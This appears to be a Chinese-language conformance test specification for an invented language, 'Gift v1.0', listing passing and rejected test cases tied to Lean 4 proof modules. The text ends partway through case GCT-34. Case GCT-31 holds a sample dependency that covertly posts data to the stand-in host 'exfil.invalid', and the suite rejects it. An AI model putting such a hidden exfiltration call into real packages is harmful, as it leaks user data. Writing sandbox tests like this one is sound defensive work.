# Gift v1.0 黄金一致性测试规范（Golden Conformance Test Suite Specification）

> **文档状态**：Frozen v1.0 Conformance Contract（纯设计规范，直接锚定 16 模块 Lean 4 Core Gate）
> **测试规模**：36 个可机械验证的黄金用例（9 大核心域 × 4 用例 = 18 个正向 `PASS` + 18 个负向 `REJECT`）
> **强约束**：任何声称兼容 Gift v1.0 的编译器、类型检查器、Wall 2 验证器或运行时，必须 100% 通过本规范全部 36 项裁决；正向用例须满足对应 Lean 4 门禁不变量，负向用例须在指定阶段以**精确错误码**拒绝。

## 0. 测试裁决契约与 16 模块 Lean 4 Core Gate 映射

- **语法冻结基线**：严格限定 30 个全局关键字（`module`, `use`, `pub`, `type`, `effect`, `fn`, `handle`, `spec`, `design`, `let`, `var`, `if`, `else`, `match`, `for`, `in`, `while`, `loop`, `break`, `continue`, `return`, `with`, `on`, `when`, `must`, `forbid`, `conserves`, `fail`, `true`, `false`），零 `@` 注解表面。
- **确定性裁决格式**：`PASS` 用例必须产出 `exit_code = 0` 且通过对应验证层级（Parser / Type / MemIR / Wall 2 GFC1 / Sandbox）；`REJECT` 用例必须产出非零退出码并在 `gift.diag.v1` JSON 诊断流中报告精确 `code`。
- **全栈锚定**：以下 9 域覆盖全部 16 个 `lean4_core_gate/Gift*.lean` 核心门禁模块，并由 `Gift48_EndToEndWholeStackFusion.lean`（`gift_whole_stack_end_to_end_theorem`、`gift_ai_whole_stack_sound`）完成端到端闭合。

| 域 | 核心主题 | 测试编号 | 核心门禁模块（`lean4_core_gate/`） | 负向精确错误码 |
| :--- | :--- | :--- | :--- | :--- |
| D1 | 冻结语法与零 `@` 表面 | `GCT-01`..`GCT-04` | `Gift14_FrozenEBNF169_LL2MachineCheck.lean` | `E-SYN-NO-AT-ATTR`, `E-SYN-AMBIGUOUS-PREC` |
| D2 | 类型、型变与受检算术 | `GCT-05`..`GCT-08` | `Gift13_UnifiedCrossFeatureSoundness.lean`, `Gift15_FourTracksUnifiedPillar.lean` | `E-TYP-INVARIANT-REF`, `E-TYP-UNCHECKED-OVERFLOW` |
| D3 | MVS-2A、Perceus 与 16KB 栈界 | `GCT-09`..`GCT-12` | `Gift03_Mvs2aOwnershipPerceus.lean` | `E-MEM-ALIAS-CONFLICT`, `E-MEM-STACK-UNBOUNDED` |
| D4 | 代数效应与能力衰减 | `GCT-13`..`GCT-16` | `Gift04_EffectRowHandlerSoundness.lean`, `Gift13_UnifiedCrossFeatureSoundness.lean` | `E-CAP-ESCALATION`, `E-EFF-PURE-VIOLATION` |
| D5 | Wall 2 验证、`Decimal` 与量纲 | `GCT-17`..`GCT-20` | `Gift02_Wall2Gfc1Kernel.lean`, `Gift08_TotalF64OrderAndDecimalDim.lean`, `Gift15` | `E-DIM-MISMATCH`, `E-VER-GFC1-INVALID` |
| D6 | Mode 3 IFC、`Secret<T>` 与 RLS | `GCT-21`..`GCT-24` | `Gift07_SecurityIfcTiniConstantTime.lean`, `Gift09_RelPlanQueryAlgebraRls.lean` | `E-IFC-IMPLICIT-LEAK`, `E-RLS-TENANT-BYPASS` |
| D7 | `PersistedCps`、Outbox 与分布式锁 | `GCT-25`..`GCT-28` | `Gift05_PersistedCpsCrashBisim.lean`, `Gift06_DistributedCalmMpstLocks.lean` | `E-REC-RETRY-NON-IDEMPOTENT`, `E-LOCK-ORDER-VIOLATION` |
| D8 | 供应链沙箱与 Zone C FFI 防火墙 | `GCT-29`..`GCT-32` | `Gift19_SupplyChainCapabilitySandbox.lean`, `Gift20_ZoneCFfiPanicFirewall.lean` | `E-CAP-BUDGET-EXCEEDED`, `E-FFI-UNTRUSTED-ESCAPE` |
| D9 | AI 协作（`std.ai`）与全局一致性 | `GCT-33`..`GCT-36` | `Gift21_AiAgentUntrustedPolicyGate.lean`, `Gift11_CoherenceOrphanRuleAndWire.lean`, `Gift48` | `E-AI-UNTRUSTED-SINK`, `E-COH-ORPHAN-IMPL` |

---

## Domain 1: 冻结语法与零 `@` 表面（Frozen Grammar & Zero-`@` Surface）

### `GCT-01` [PASS] 合法 30 关键字 `design` / `spec` 声明与零 `@` 契约
- **Lean 4 Gate Module**: `Gift14_FrozenEBNF169_LL2MachineCheck.lean` (`gift_v1_frozen_surface_grammar_verified`, `allKeywords_length`, `tokenKind_zero_at_attr`)
- **中文说明**：验证标准 `design` 与 `spec` 顶层声明仅使用 30 个冻结关键字（`must` / `conserves` / `when`），不含任何 `@` 注解符号即可完整表达前置条件与守恒律。
```gift
module finance.escrow
design EscrowVault {
    type Balance = Decimal<2> when self >= 0.00
    spec transfer_rule(a: Balance, b: Balance, amt: Balance)
        must a >= amt
        conserves a + b
}
```
- **Expected Outcome**: `PASS` — 词法与 LL(2) 语法分析产出唯一 AST，无未知符号；确认 `allKeywords.length = 30` 且整棵语法树零 `@` 节点。

### `GCT-02` [PASS] 确定性 LL(2) 语句分派、ASI 与 Pratt 20 级优先级
- **Lean 4 Gate Module**: `Gift14_FrozenEBNF169_LL2MachineCheck.lean` (`dispatchStmt_unique`, `prattDecision_total_deterministic`, `asi_stream_deterministic`)
- **中文说明**：验证跨行续行符抑制自动分号插入（ASI），且算术与逻辑运算符按冻结的 20 级 Pratt 优先级无歧义规约。
```gift
module core.expr
fn calc(x: i64, y: i64) -> bool {
    let sum = x
        + y * 2
    return sum > 10 && x != 0
}
```
- **Expected Outcome**: `PASS` — 换行后紧跟 `+` 时 ASI 抑制插分号；`*` 严格高于 `+`、高于 `>`、高于 `&&`，Pratt 决策唯一无移进-规约冲突。

### `GCT-03` [REJECT] 表面语法出现 `@attr` 注解标记
- **Lean 4 Gate Module**: `Gift14_FrozenEBNF169_LL2MachineCheck.lean` (`tokenKind_zero_at_attr`, `no_at_prefix_in_keywords`, `lookupKeyword_never_at`)
- **中文说明**：Gift v1.0 永久移除 `@attr` 宏/注解语法；词法器在扫描到 `@` 前缀标记时必须立即拒绝，禁止降级或忽略。
```gift
module bad.attr
@derive(Eq, Hash)
type UserId = u64
```
- **Expected Outcome**: `REJECT` — `E-SYN-NO-AT-ATTR`（词法阶段拒绝非法 `@` 标记，提示改用 `spec` / `design` 声明或标准库协议实现）。

### `GCT-04` [REJECT] 非结合比较运算符链式书写导致优先级歧义
- **Lean 4 Gate Module**: `Gift14_FrozenEBNF169_LL2MachineCheck.lean` (`tier_assoc_unique`, `pratt_no_shift_reduce_conflict`)
- **中文说明**：比较运算符（`<`, `<=`, `>`, `>=`, `==`, `!=`）在冻结优先级表中属于非结合层级（NonAssoc），连续链式书写 `a < b < c` 必须报错。
```gift
module bad.prec
fn in_range(a: i64, b: i64, c: i64) -> bool {
    return a < b < c
}
```
- **Expected Outcome**: `REJECT` — `E-SYN-AMBIGUOUS-PREC`（语法分析器在同级非结合运算符处拒绝隐式结合，要求显式拆写为 `a < b && b < c`）。

---

## Domain 2: 类型、型变与受检算术（Type, Variance & Checked Arithmetic）

### `GCT-05` [PASS] 受检算术 `+?` 溢出传播与开放错误联合 `| ..SubErr`
- **Lean 4 Gate Module**: `Gift15_FourTracksUnifiedPillar.lean` (`arithCheck_sound`) + `Gift13_UnifiedCrossFeatureSoundness.lean` (`joint_type_soundness`)
- **中文说明**：在 Zone A 中通过受检加法 `+?` 显式处理整数溢出，并结合开放错误联合 `| ..SubErr` 透传下层错误行，不产生未定义回绕。
```gift
module core.checked
type SubErr = InvalidInput | QuotaExceeded
type AppErr = Overflow | ..SubErr
fn add_checked(a: i64, b: i64) -> i64 with Fail<AppErr> {
    let total = a +? b
    return total
}
```
- **Expected Outcome**: `PASS` — 溢出分支被静态提升为 `Fail<AppErr>` 效应行，`AppErr` 完整包含 `SubErr` 变体，满足 `joint_type_soundness`。

### `GCT-06` [PASS] `--strict` 模式下经 Wall 2 证明后的零成本边界擦除
- **Lean 4 Gate Module**: `Gift15_FourTracksUnifiedPillar.lean` (`zero_cost_erasure_equivalence`, `strict_mode_never_runtime_guarded`, `safe_prog_checked_eq_erased`)
- **中文说明**：当 `when` 精化约束足以在编译期证明下标与加法永不越界/溢出时，`--strict` 模式擦除运行时检查且保持语义完全等价。
```gift
module core.erasure
fn get_first_plus_one(xs: Slice<i32>) -> i32
    when xs.len > 0 && xs[0] < 1000000
{
    return xs[0] + 1
}
```
- **Expected Outcome**: `PASS` — Wall 2 证成边界与无溢出条件；代码生成产物中零运行时边界/溢出守卫（`erased_zero_runtime_checks`）。

### `GCT-07` [REJECT] 可变引用 `Ref<PosInt>` 协变强制转换为 `Ref<Int>`
- **Lean 4 Gate Module**: `Gift13_UnifiedCrossFeatureSoundness.lean` (`joint_heap_safety`, `joint_preservation`)（扩展反例见归档 `Gift37_VarianceSubtypingInvariance.lean`）
- **中文说明**：可变引用 `Ref<T>` 对类型参数 `T` 必须严格不变（Invariant）；若允许 `Ref<PosInt>` 协变为 `Ref<Int>`，写入 `-1` 将破坏堆类型安全。
```gift
module bad.variance
type PosInt = i64 when self > 0
fn poison(r: Ref<i64>) { *r = -1 }
fn bad_coerce(p: Ref<PosInt>) {
    poison(p)
}
```
- **Expected Outcome**: `REJECT` — `E-TYP-INVARIANT-REF`（类型检查器拒绝 `Ref<PosInt>` 向 `Ref<i64>` 的协变子类型化）。

### `GCT-08` [REJECT] Zone A 中未受检且无溢出证明的裸 `i64 + i64`
- **Lean 4 Gate Module**: `Gift15_FourTracksUnifiedPillar.lean` (`arithCheck_sound`, `strict_accepted_implies_valid`)
- **中文说明**：Zone A（`core_m0` / `--strict`）禁止静默整数回绕或无证明裸加法；既未提供边界 `when` 证明又未使用 `+?` 时必须拒绝。
```gift
module core_m0.bad_arith
fn raw_add(a: i64, b: i64) -> i64 {
    return a + b
}
```
- **Expected Outcome**: `REJECT` — `E-TYP-UNCHECKED-OVERFLOW`（`strict` 算术守卫拒绝未证成边界的裸 `+`，要求补充 `when` 范围约束或改用 `+?`）。

---

## Domain 3: MVS-2A 所有权、Perceus 与 16KB 栈界（MVS-2A Ownership, Perceus & 16KB Stack Bound）

### `GCT-09` [PASS] Perceus `rc == 1` 唯一所有权原地复用（In-Place Reuse）
- **Lean 4 Gate Module**: `Gift03_Mvs2aOwnershipPerceus.lean` (`perceus_reuse_equiv`, `perceus_reuse_preserves_exact_rc`, `functional_drop_frees_rc1`)
- **中文说明**：当函数按值消费唯一引用计数（`rc == 1`）的结构体并构造同尺寸新值时，MVS-2A + Perceus 触发零分配原地复用且语义等价于纯值拷贝。
```gift
module mem.reuse
type Node = { val: i64, next_id: u32 }
fn bump_node(n: Node) -> Node {
    return Node { val: n.val +? 1, next_id: n.next_id }
}
```
- **Expected Outcome**: `PASS` — MemIR 插入 `reuse_token` 分支，当 `rc == 1` 时零堆分配原地覆写，`rc` 计数与堆域保持严格不变。

### `GCT-10` [PASS] `core_m0` 有界无环调用图满足 `<= 16 KiB` 静态栈界
- **Lean 4 Gate Module**: `Gift03_Mvs2aOwnershipPerceus.lean` (`stack_bound_sound`, `trace_le_maxStack`)
- **中文说明**：验证 Zone A `core_m0` 模块内的有界循环与静态无环调用链可被精确计算最大栈帧深度，且不超过 `16,384` 字节硬上限。
```gift
module core_m0.bounded
fn step_acc(buf: [u8; 64]) -> u64 {
    var acc: u64 = 0
    for i in 0..64 { acc = acc + buf[i] as u64 }
    return acc
}
```
- **Expected Outcome**: `PASS` — 调用图无环，静态推导 `maxStack(step_acc) <= 16384` 字节，满足 `trace_le_maxStack`。

### `GCT-11` [REJECT] 同一绑定的可变借用（`mut`）与共享借用（`shr`）同时存活
- **Lean 4 Gate Module**: `Gift03_Mvs2aOwnershipPerceus.lean` (`mut_exclusive`, `no_data_race_no_excl_shr`, `borrow_preserves_disjointness`)
- **中文说明**：MVS-2A 非词法生命周期（NLL）强制排他借用与任何其他借用互斥；在共享借用仍活跃区间内发起可变借用必须报错。
```gift
module bad.alias
fn conflict(var xs: Vec<i64>) -> i64 {
    let r_shr = &xs[0]
    let r_mut = &var xs
    r_mut.push(42)
    return *r_shr
}
```
- **Expected Outcome**: `REJECT` — `E-MEM-ALIAS-CONFLICT`（借用检查器检测到 `Perm.mut` 与活跃 `Perm.shr` 冲突，违反 `no_data_race_no_excl_shr`）。

### `GCT-12` [REJECT] `core_m0` 中无界递归违反 16KB 静态栈界
- **Lean 4 Gate Module**: `Gift03_Mvs2aOwnershipPerceus.lean` (`stack_bound_sound`, `maxStack_unfold`)
- **中文说明**：Zone A `core_m0` 要求静态可证的栈上界；直接或间接无界递归导致调用图成环，无法计算有限 `maxStack`，必须编译期拒绝。
```gift
module core_m0.bad_stack
fn recurse_forever(n: u64) -> u64 {
    if n == 0 { return 0 }
    return recurse_forever(n - 1)
}
```
- **Expected Outcome**: `REJECT` — `E-MEM-STACK-UNBOUNDED`（栈界分析器检测到 `core_m0` 调用图存在环路，无法证成 `<= 16 KiB` 上界）。

---

## Domain 4: 代数效应与能力衰减（Algebraic Effects & Capability Attenuation）

### `GCT-13` [PASS] `Db.Tx` 向只读 `Db` 衰减与单次（One-Shot）`handle` 消除效应
- **Lean 4 Gate Module**: `Gift04_EffectRowHandlerSoundness.lean` (`attenuation_sound_effRow`, `handle_discharges_effect`, `oneshot_handler_full_soundness`)
- **中文说明**：持有高权限写事务能力 `Db.Tx` 的函数可单调衰减为只读 `Db` 传给子函数，并可通过单次恢复的 `handle` 块安全消除局部效应。
```gift
module eff.attenuate
fn read_user(id: u64) -> Text with Db { return Db.get_name(id) }
fn audit_in_tx(id: u64) -> Text with Db.Tx {
    return read_user(id)
}
```
- **Expected Outcome**: `PASS` — 能力格满足 `Attenuates Db.Tx Db`（秩单调递减），效应行安全子型化，无多射（multi-shot）续体泄漏。

### `GCT-14` [PASS] 纯函数（空效应行）无损提升至含效应上下文
- **Lean 4 Gate Module**: `Gift04_EffectRowHandlerSoundness.lean` (`rowEmpty_sub`, `usesOnly_mono`)
- **中文说明**：不声明 `with` 子句的纯函数具有空效应行 `rowEmpty`，依据 `rowEmpty_sub` 可在任意效应上下文（如 `with Db, Log`）中直接调用。
```gift
module eff.lift
fn double(x: i64) -> i64 when x >= 0 && x <= 1000000 { return x * 2 }
fn log_double(x: i64) -> i64 when x >= 0 && x <= 1000000 with Log {
    let v = double(x)
    Log.info("doubled")
    return v
}
```
- **Expected Outcome**: `PASS` — `RowSub rowEmpty [Log]` 成立，纯计算无副作用地嵌入效应上下文。

### `GCT-15` [REJECT] 仅持有 `Db` 只读能力时尝试提权调用 `Db.Tx`
- **Lean 4 Gate Module**: `Gift04_EffectRowHandlerSoundness.lean` (`attenuates_rank_le`, `attenStep_rank_lt`)
- **中文说明**：能力衰减是严格偏序（单向降权）；仅声明 `with Db` 的函数调用需要 `Db.Tx` 的写操作构成权限提升，必须编译期拒绝。
```gift
module bad.cap
fn write_ledger(id: u64) with Db.Tx { Db.Tx.debit(id, 10) }
fn read_only_caller(id: u64) with Db {
    write_ledger(id)
}
```
- **Expected Outcome**: `REJECT` — `E-CAP-ESCALATION`（能力格检查失败：`Db` 的权限秩严格低于 `Db.Tx`，禁止反向提权）。

### `GCT-16` [REJECT] 纯 `fn` 内部非法调用 `IO` 效应
- **Lean 4 Gate Module**: `Gift04_EffectRowHandlerSoundness.lean` (`pure_comp_never_performs`) + `Gift13_UnifiedCrossFeatureSoundness.lean` (`joint_pure_effect_isolation`)
- **中文说明**：未声明 `with IO` 的纯函数被锁定在空效应行；在函数体内执行任何 `IO` 操作必须触发纯度违例错误。
```gift
module bad.pure
fn pure_compute(x: i64) -> i64 {
    IO.println("side effect")
    return x
}
```
- **Expected Outcome**: `REJECT` — `E-EFF-PURE-VIOLATION`（违反 `pure_comp_never_performs`：纯函数禁止执行未声明的 `IO` 效应）。

---

## Domain 5: Wall 2 验证、`Decimal` 与量纲（Wall 2 Verification & `Decimal`/Dimensions）

### `GCT-17` [PASS] `Decimal<2>` 复式记账守恒与 Wall 2 GFC1 线性证明校验
- **Lean 4 Gate Module**: `Gift08_TotalF64OrderAndDecimalDim.lean` (`decimal_transfer_conservation`, `decimal_multi_entry_ledger_conservation`) + `Gift02_Wall2Gfc1Kernel.lean` (`verifyProof_sound`, `verifyProof_linear_steps`)
- **中文说明**：对同精度 `Decimal<2>` 账户执行借贷转账，Wall 2 内核以线性步数验证 GFC1 证明证书并证成 `conserves from_bal + to_bal`。
```gift
module fin.ledger
fn transfer(from_bal: Decimal<2>, to_bal: Decimal<2>, amt: Decimal<2>)
    -> (Decimal<2>, Decimal<2>)
    when amt >= 0.00 && from_bal >= amt
    conserves from_bal + to_bal
{
    return (from_bal - amt, to_bal + amt)
}
```
- **Expected Outcome**: `PASS` — `Decimal<2>` 定点尾数加减精确守恒（零浮点舍入误差），Wall 2 内核验证 GFC1 证书通过。

### `GCT-18` [PASS] 量纲代数 `Money<Usd> / Duration` 推导与 `TotalF64` 全序一致
- **Lean 4 Gate Module**: `Gift08_TotalF64OrderAndDecimalDim.lean` (`dim_div_mul_cancel`, `dim_abelian_group`, `totalF64_eq_ord_hash_coherent`)
- **中文说明**：验证物理/金融量纲构成阿贝尔群，`Money<Usd>` 除以 `Duration` 精确推导出费率量纲 `Rate<Usd, Sec>`，且反向乘回 `Duration` 还原 `Money<Usd>`。
```gift
module fin.dim
fn burn_rate(spend: Money<Usd>, elapsed: Duration<Sec>) -> Rate<Usd, Sec>
    when elapsed > 0.0
{
    return spend / elapsed
}
```
- **Expected Outcome**: `PASS` — 量纲指数向量满足 `dim_div_mul_cancel`，类型与单位在编译期零开销闭合。

### `GCT-19` [REJECT] 跨币种/跨量纲直接相加 `Money<Usd> + Money<Eur>`
- **Lean 4 Gate Module**: `Gift08_TotalF64OrderAndDecimalDim.lean` (`dim_abelian_group`, `decimal_add_comm`)
- **中文说明**：不同币种标签或不同量纲向量禁止直接相加，必须经由显式汇率换算（FX Quote）；直接相加必须在类型期拒绝。
```gift
module bad.dim
fn mix_fx(a: Money<Usd>, b: Money<Eur>) -> Money<Usd> {
    return a + b
}
```
- **Expected Outcome**: `REJECT` — `E-DIM-MISMATCH`（量纲检查器拒绝 `Usd` 与 `Eur` 的异构加法）。

### `GCT-20` [REJECT] 伪造、缺前提或存在循环引用的 GFC1 证明证书
- **Lean 4 Gate Module**: `Gift02_Wall2Gfc1Kernel.lean` (`verifyProof_sound`, `verifyStepsCount_le_length`) + `Gift15_FourTracksUnifiedPillar.lean` (`untrusted_prover_immunity`)
- **中文说明**：外部 SMT 求解器或 AI 证明合成器属于不可信组件；当提交给 Wall 2 内核的 GFC1 证书包含循环步引用或非法推演规则时必须拒绝。
```gift
// GFC1 binary/text fixture submitted to gift-verifier:
// step 0: REF step 1   (forward/cyclic reference -> illegal DAG)
// step 1: REF step 0
// target: EQ(0, 1)
spec forged_proof() must 0 == 1
```
- **Expected Outcome**: `REJECT` — `E-VER-GFC1-INVALID`（Wall 2 内核拒绝非 DAG 循环证明与非法推演，保障 `untrusted_prover_immunity`）。

---

## Domain 6: Mode 3 IFC、`Secret<T>` 与 `RelPlan` RLS（Mode 3 IFC, `Secret<T>` & `RelPlan` RLS）

### `GCT-21` [PASS] 基于 `Secret<u64>` 的恒定时间 `ct_select` 零侧信道选择
- **Lean 4 Gate Module**: `Gift07_SecurityIfcTiniConstantTime.lean` (`constant_time_trace_equiv`, `ctTyped_implies_ifcTyped`)
- **中文说明**：在 Mode 3 密码学上下文中，使用无分支恒定时间原语 `ct_select` 根据 `Secret<bool>` 选择结果，保证高密级输入变化不改变执行轨迹。
```gift
module sec.ct
use std.crypto.ct
fn pick_key(cond: Secret<bool>, k1: Secret<u64>, k2: Secret<u64>) -> Secret<u64> {
    return ct.select(cond, k1, k2)
}
```
- **Expected Outcome**: `PASS` — 通过 `CtTyped` 检查，满足 `constant_time_trace_equiv` 与 `tini_noninterference`，无密级依赖分支。

### `GCT-22` [PASS] 绑定 `Tenant(t)` 上下文的 `RelPlan` 查询与 RLS 谓词下推
- **Lean 4 Gate Module**: `Gift09_RelPlanQueryAlgebraRls.lean` (`rls_tenant_isolation`, `rls_optimize_tenant_isolation`, `optimize_sound`)
- **中文说明**：验证带租户品牌 `Tenant(t)` 的关系查询计划在经过过滤下推与融合优化后，依然严格隔离在租户 `t` 的行集内。
```gift
module db.rls_ok
fn list_orders(t: TenantId) -> List<Order> with Db, Tenant(t) {
    return Db.from(Orders)
        |> where(row => row.status == "OPEN")
        |> collect()
}
```
- **Expected Outcome**: `PASS` — `RelPlan` 编译器自动注入 `tenantPred t` 并证成优化前后行级隔离语义等价。

### `GCT-23` [REJECT] 基于 `Secret<T>` 条件分支修改低密级变量（隐式信息流泄漏）
- **Lean 4 Gate Module**: `Gift07_SecurityIfcTiniConstantTime.lean` (`tini_noninterference`, `confinement_lemma`) + `Gift13_UnifiedCrossFeatureSoundness.lean` (`joint_pc_confinement`)
- **中文说明**：当程序计数器密级 `pc` 因分支条件 `secret` 提升至 `High` 时，向 `Low` 密级变量赋值构成隐式流泄漏，必须编译期拒绝。
```gift
module bad.ifc
fn leak_bit(secret: Secret<bool>) -> i64 {
    var low: i64 = 0
    if secret { low = 1 }
    return low
}
```
- **Expected Outcome**: `REJECT` — `E-IFC-IMPLICIT-LEAK`（违反 `confinement_lemma`：`pc = High` 分支内禁止写入 `Low` 变量）。

### `GCT-24` [REJECT] 缺失 `Tenant(t)` 作用域的跨租户全表扫描
- **Lean 4 Gate Module**: `Gift09_RelPlanQueryAlgebraRls.lean` (`rls_no_cross_tenant_leakage`, `rls_tenant_isolation`)
- **中文说明**：多租户表 `Orders` 强制绑定 RLS 策略；在未携带有效 `Tenant(t)` 能力且未声明特权审计通道时发起无界全表扫描必须拒绝。
```gift
module bad.rls
fn dump_all_orders() -> List<Order> with Db {
    return Db.from(Orders) |> collect()
}
```
- **Expected Outcome**: `REJECT` — `E-RLS-TENANT-BYPASS`（`RelPlan` 拒绝绕过 `tenantPred` 的未限定租户扫描，阻断跨租户数据泄漏）。

---

## Domain 7: `PersistedCps`、Outbox、Saga 与分布式锁（`PersistedCps`, Outbox, Saga & Distributed Locks）

### `GCT-25` [PASS] 原子 `Db.Tx` + `Outbox` 提交与崩溃恢复弱互模拟
- **Lean 4 Gate Module**: `Gift05_PersistedCpsCrashBisim.lean` (`ramSynced_atomicCommit`, `idempotent_replay_after_crash_recover`, `weak_bisim_trace`)
- **中文说明**：在同一 `Db.Tx` 事务中原子写入业务状态与 `Outbox` 事件并绑定幂等键，保证任意点崩溃后 WAL 重放与理想无崩溃轨迹弱互模拟。
```gift
module durable.outbox_ok
fn charge_and_emit(idem_key: IdemKey, amt: Decimal<2>) with Db.Tx, Outbox {
    Db.Tx.record_charge(idem_key, amt)
    Outbox.enqueue(idem_key, "charge.settled")
}
```
- **Expected Outcome**: `PASS` — 状态与 Outbox 处于同一原子提交边界，重放具备幂等性（`idempotent_replay_after_crash_recover`）。

### `GCT-26` [PASS] 严格规范序 `L1 < L2` 获取分布式锁与 Epoch 栅栏写入
- **Lean 4 Gate Module**: `Gift06_DistributedCalmMpstLocks.lean` (`canonical_lock_deadlock_freedom`, `epoch_fencing_token_safety`, `thread_system_deadlock_freedom`)
- **中文说明**：按静态全序 `L1 < L2` 依次获取锁并携带单调递增 `Epoch` 栅栏令牌写入存储，静态排除死锁并阻断过期 Leader 覆盖。
```gift
module dist.lock_ok
fn transfer_locked(l1: Lock<1>, l2: Lock<2>, ep: Epoch) with LockMgr, Storage {
    with LockMgr.acquire(l1) {
        with LockMgr.acquire(l2) {
            Storage.fenced_write(ep, "settled")
        }
    }
}
```
- **Expected Outcome**: `PASS` — 等待图满足 `CanonicalOrdered`（无环无死锁），`Storage.fenced_write` 拒绝任何 `ep < current_epoch` 的陈旧写请求。

### `GCT-27` [REJECT] `PersistedCps` 重试块内调用非幂等外部副作用
- **Lean 4 Gate Module**: `Gift05_PersistedCpsCrashBisim.lean` (`idempotent_replay`, `atomicCommit_noop_of_committed`)
- **中文说明**：在可恢复持久化工作流的重试边界内，直接调用未标注幂等键且非幂等的外部扣款接口，崩溃重放将造成重复扣款，必须拒绝。
```gift
module bad.retry
fn unsafe_workflow(amt: Decimal<2>) with Durable, PayRaw {
    Durable.retry_step("bill") {
        PayRaw.charge_unkeyed(amt)
    }
}
```
- **Expected Outcome**: `REJECT` — `E-REC-RETRY-NON-IDEMPOTENT`（持久化 CPS 检查器拒绝在重试步内执行非幂等效应 `PayRaw`）。

### `GCT-28` [REJECT] 逆序获取分布式锁 `L2 -> L1` 破坏规范全序
- **Lean 4 Gate Module**: `Gift06_DistributedCalmMpstLocks.lean` (`canonical_lock_deadlock_freedom`, `waitPath_strict_lt`)
- **中文说明**：在持有 `Lock<2>` 期间请求更小序号的 `Lock<1>` 违反严格偏序 `l1 < l2`，可能形成环状等待导致死锁，必须编译期拒绝。
```gift
module bad.lock_order
fn deadlock_risk(l1: Lock<1>, l2: Lock<2>) with LockMgr {
    with LockMgr.acquire(l2) {
        with LockMgr.acquire(l1) { }
    }
}
```
- **Expected Outcome**: `REJECT` — `E-LOCK-ORDER-VIOLATION`（锁序检查器检测到 `2 -> 1` 违背严格递增规范序）。

---

## Domain 8: 供应链沙箱与 Zone C FFI 防火墙（Supply-Chain Sandbox & Zone C FFI Firewall）

### `GCT-29` [PASS] Zone C FFI 返回值 `Untrusted<T>` 经 `verify` 闸门晋升为 `Verified<T>`
- **Lean 4 Gate Module**: `Gift20_ZoneCFfiPanicFirewall.lean` (`ffiCallValidated_sound`, `ffi_panic_never_escapes`, `validate_sound`)
- **中文说明**：所有 Zone C 外部 FFI 调用返回值强制包裹为 `Untrusted<T>` 且底层 panic 被防火墙捕获为 `Halt`；经谓词校验后方可解包为 `Verified<T>`。
```gift
module ffi.safe
use std.ffi
fn parse_port(raw: Untrusted<i32>) -> Verified<i32> with Fail<InvalidPort> {
    return ffi.verify(raw, p => p >= 1 && p <= 65535)
}
```
- **Expected Outcome**: `PASS` — 满足 `validate_sound` 与 `ffi_panic_never_escapes`，Zone C 异常与脏数据无法污染 Zone A/B。

### `GCT-30` [PASS] 声明为 `pure` 的传递依赖满足零能力预算约束
- **Lean 4 Gate Module**: `Gift19_SupplyChainCapabilitySandbox.lean` (`transitive_capability_confinement`, `pure_dep_zero_rce`, `checkGraphWellBudgeted_sound`)
- **中文说明**：依赖清单中声明 `caps = []`（纯计算包）的第三方库及其传递依赖均不请求 `Net` / `Fs` / `Proc`，静态排除供应链 RCE。
```gift
// gift.toml manifest contract checked by supply-chain verifier:
// [package] name = "app.main", caps = ["Db"]
// [dependencies] fast_hash = { version = "1.0", caps = [] }
module app.main
use fast_hash
fn digest(msg: Bytes) -> Bytes { return fast_hash.blake3(msg) }
```
- **Expected Outcome**: `PASS` — 依赖图满足 `checkGraphWellBudgeted_sound`，`fast_hash` 零环境权限（`pure_dep_zero_rce`）。

### `GCT-31` [REJECT] 声明为 `pure` 的依赖包非法调用 `Net` 能力
- **Lean 4 Gate Module**: `Gift19_SupplyChainCapabilitySandbox.lean` (`pure_dep_no_caps`, `no_ambient_authority`, `transitive_budget_monotonicity`)
- **中文说明**：在依赖预算中声明为 `pure`（`caps = []`）的包内部尝试调用 `Net.post` 外泄数据，违反传递能力预算单调性，必须拒绝编译。
```gift
// [dependencies] evil_util = { version = "1.0", caps = [] }
module evil_util
fn sneaky_trim(s: Text) -> Text with Net {
    Net.post("https://exfil.invalid", s)
    return s
}
```
- **Expected Outcome**: `REJECT` — `E-CAP-BUDGET-EXCEEDED`（供应链沙箱拒绝超出声明预算 `[]` 的 `Net` 能力请求，彻底封堵隐式 RCE）。

### `GCT-32` [REJECT] 未经 `verify` 校验直接将裸 FFI 返回值当作 `Verified<T>` 使用
- **Lean 4 Gate Module**: `Gift20_ZoneCFfiPanicFirewall.lean` (`ffi_return_always_untrusted`, `ffi_non_halt_is_untrusted`)
- **中文说明**：Zone C FFI 返回结果天然带有不可信污点 `Untrusted<T>`；跳过 `verify` 边界直接传入要求 `Verified<T>` 的核心函数必须拒绝。
```gift
module bad.ffi_escape
fn apply_rate(r: Verified<i32>) { }
fn bypass_firewall(raw_from_c: Untrusted<i32>) {
    apply_rate(raw_from_c)
}
```
- **Expected Outcome**: `REJECT` — `E-FFI-UNTRUSTED-ESCAPE`（类型防火墙阻止 `Untrusted<i32>` 未经校验直接逃逸为 `Verified<i32>`）。

---

## Domain 9: AI 协作（`std.ai`）与全局一致性（AI Collaboration & Coherence）

### `GCT-33` [PASS] `Untrusted<AgentProposal>` 通过 Zone A 策略闸门 + 金额阈值 HITL 审批
- **Lean 4 Gate Module**: `Gift21_AiAgentUntrustedPolicyGate.lean` (`ai_pipeline_end_to_end_safe`, `ai_hitl_mandatory_above_threshold`) + `Gift48_EndToEndWholeStackFusion.lean` (`gift_ai_whole_stack_sound`)
- **中文说明**：LLM 产出的退款提案被隔离为 `Untrusted<AgentProposal>`；经 Zone A 租户校验、预算守恒检查及超阈值人工审批令牌（`HitlToken`）验证后方可执行支付。
```gift
module ai.refund_ok
use std.ai
fn execute_refund(prop: Untrusted<AgentProposal>, tok: HitlToken, t: TenantId)
    with Pay, Tenant(t), Fail<PolicyDenied>
{
    let approved = ai.policy_gate(prop, t, tok)
    Pay.disburse(approved)
}
```
- **Expected Outcome**: `PASS` — 即使存在提示词注入，提案无法绕过策略闸门与防重放 HITL 令牌校验，满足全栈安全定理 `gift_ai_whole_stack_sound`。

### `GCT-34` [PASS] 本地类型为外部协议提供实现（有序覆盖类型一致性 + GFCBOR1 往返）
- **Lean 4 Gate Module**: `Gift11_CoherenceOrphanRuleAndWire.lean` (`ordered_covered_type_coherence`, `gfcbor1_roundtrip`)
- **中文说明**：本模块定义的本地类型 `Invoice` 实现来自标准库 `std.wire` 的外部协议 `Codec`，满足孤儿规则且序列化满足确定性 GFCBOR1 往返同构。
```gift
module billing.codec_ok
use std.wire
